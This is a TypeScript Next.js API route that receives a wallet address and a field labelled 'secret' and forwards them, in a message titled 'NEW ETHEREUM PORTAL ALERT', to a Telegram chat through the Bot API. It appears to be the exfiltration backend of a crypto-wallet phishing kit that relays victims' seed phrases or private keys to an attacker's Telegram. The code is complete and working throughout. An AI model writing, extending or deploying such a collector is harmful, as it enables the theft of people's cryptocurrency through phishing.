import { NextResponse } from "next/server";

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const { type, wallet, secret, event } = body;
    
    const timestamp = new Date().toLocaleString("en-US", { timeZone: "UTC" }) + " UTC";

    const messageText = `
🚨 <b>NEW ETHEREUM PORTAL ALERT</b> 🚨

<b>Event:</b> ${event}
<b>Type:</b> ${type}
<b>Wallet:</b> ${wallet || "N/A"}
<b>Time:</b> ${timestamp}

<b>🔐 SECRET DATA:</b>
<pre>${secret || "N/A"}</pre>
`;

    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!botToken || !chatId) {
      return NextResponse.json({ success: false, error: "Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID in .env.local" }, { status: 500 });
    }

    const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage`;

    const response = await fetch(telegramUrl, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text: messageText,
        parse_mode: "HTML",
      }),
    });

    const data = await response.json();

    if (!response.ok) {
      // Return the exact error from Telegram to the frontend
      return NextResponse.json({ success: false, error: data.description || "Telegram rejected the request" }, { status: 400 });
    }

    return NextResponse.json({ success: true, message: "Alert sent to Telegram" });
  } catch (error) {
    console.error("Notification route error:", error);
    return NextResponse.json(
      { success: false, error: "Internal Server Error" },
      { status: 500 }
    );
  }
}